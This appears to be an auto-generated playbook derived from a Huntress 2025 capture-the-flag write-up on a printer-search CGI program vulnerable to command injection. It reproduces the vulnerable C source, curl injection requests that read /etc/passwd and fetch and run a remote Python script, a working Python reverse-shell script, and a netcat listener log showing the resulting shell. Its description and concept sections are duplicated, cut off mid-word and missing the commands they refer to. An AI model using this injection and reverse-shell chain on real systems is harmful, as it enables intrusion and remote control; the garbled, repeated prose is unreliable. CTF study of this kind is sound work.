# 01 Phasing Through Printers

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6C4A044203B36A8B`
> Repository: r34w0k3n/huntress2025
> Original path: Challenges/Day 15/01 - Phasing Through Printers.md
> Source: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2015/01%20-%20Phasing%20Through%20Printers.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Huntress 2025
**Difficulty:** 

## Description

Category: Miscellaneous Author: Soups71 The challenge ZIP contains two files: www/index.html and cgi-bin/search.c. The latter is vulnerable to command injection: User input is directly interpolated into a command with no filtering. An example of abusing it: After confirming that this worked and that Python was on the box, I stood up a connectback shell. The above command prior to URL encoding was this: The above downloaded and executed the following Python script: Finally, in my connectback listener: I already knew the flag was in root's home directory, so the next step was to hunt for privilege escalation vectors. I found a non-standard SUID binary named admin_help. I sent it back to my Kali machine via curl: This was the pseudo-C of the main function as returned by IDA: This made privilege escalation incredibly simple. My script can't include the string sh in it, but... So what? And th

## Concept

Category: Miscellaneous Author: Soups71 The challenge ZIP contains two files: www/index.html and cgi-bin/search.c. The latter is vulnerable to command injection: User input is directly interpolated into a command with no filtering. An example of abusing it: After confirming that this worked and that Python was on the box, I stood up a connectback shell. The above command prior to URL encoding was this: The above downloaded and executed the following Python script: Finally, in my connectback listener: I already knew the flag was in root's home directory, so the next step was to hunt for privilege escalation vectors. I found a non-standard SUID binary named admin_help. I sent it back to my Kali machine via curl: This was the pseudo-C of the main function as returned by IDA: This made privilege escalation incredibly simple. My script can't include the string sh in it, but... So what? And th

## Objective

Reproduce the documented solution for 01 Phasing Through Printers and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
#include 
#include 
#include 
#include 
#include 
#include 

void urldecode2(char *dst, char *src)
{
        char a, b;
        while (*src) {
                if ((*src == '%') &&
                    ((a = src[1]) && (b = src[2])) &&
                    (isxdigit(a) && isxdigit(b))) {
                        if (a >= 'a')
                                a -= 'a'-'A';
                        if (a >= 'A')
                                a -= ('A' - 10);
                        else
                                a -= '0';
                        if (b >= 'a')
                                b -= 'a'-'A';
                        if (b >= 'A')
                                b -= ('A' - 10);
                        else
                                b -= '0';
                        *dst++ = 16*a+b;
                        src+=3;
                } else if (*src == '+') {
                        *dst++ = ' ';
                        src++;
                } else {
                        *dst++ = *src++;
                }
        }
        *dst++ = '\0';
}
int main ()
{
   char *env_value;
   char *save_env;

   printf("Content-type: text/html\n\n");
   save_env = getenv("QUERY_STRING"); 
   if (strncmp(save_env, "q=", 2) == 0) {
        memmove(save_env, save_env + 2, strlen(save_env + 2) + 1);
      
    }

   char *decoded = (char *)malloc(strlen(save_env) + 1);

   urldecode2(decoded, save_env);

   char first_part[] = "grep -R -i ";
   char last_part[] = " /var/www/html/data/printer_drivers.txt" ;
   size_t totalLength = strlen(first_part) + strlen(last_part) + strlen(decoded) + 1;
   char *combinedString = (char *)malloc(totalLength);
   if (combinedString == NULL) {
        printf("Failed to allocate memory");
        return 1;
   }
   strcpy(combinedString, first_part);
   strcat(combinedString, decoded);
   strcat(combinedString, last_part);
   FILE *fp;
   char buffer[1024];

   fp = popen(combinedString, "r");
   if (fp == NULL) {
      printf("Error running command\n");
      return 1;
   }
   while (fgets(buffer, sizeof(buffer), fp) != NULL) {
      printf("%s", buffer);
   }

   pclose(fp);

   fflush(stdout);
   free(combinedString);
   free(decoded);
   exit (0);
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl -s "http://{target_ip}/cgi-bin/search.cgi?q=root+/etc/passwd+#"
/etc/passwd:<REDACTED_SECRET>
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl -s "http://{target_ip}/cgi-bin/search.cgi?q=root%20/etc/passwd%20%26%26%20python3%20-c%20%22%24%28curl%20-s%20http%3A//{target_ip}/shell_tcp.py%29%22%2010.200.2.233%201337%20%23"
root:x:0:0:root:/root:/bin/bash
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** root /etc/passwd && python3 -c \"$(curl -s http://{target_ip}/shell_tcp.py)\" {target_ip} 1337 #

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
#!/usr/bin/env python3
import os
import socket
import sys
import pty

if os.fork() == 0:
    cb = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    cb.connect((sys.argv[1], int(sys.argv[2])))

    os.dup2(cb.fileno(), 0)
    os.dup2(cb.fileno(), 1)
    os.dup2(cb.fileno(), 2)

    pty.spawn("/bin/sh")

    cb.close()
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** $ rlwrap nc -vvlp 1337 
listening on [any] 1337 ...
{target_ip}: inverse host lookup failed: Unknown host
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 53540
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
$ hostname
70aafe2a0fed
$ ls
search.c  search.cgi

## Source

- Repository: `r34w0k3n/huntress2025`
- Path: `Challenges/Day 15/01 - Phasing Through Printers.md`
- Commit: `e8395f3ac8eff608ab82671ec61d68ab1e0e9867`
- URL: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2015/01%20-%20Phasing%20Through%20Printers.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
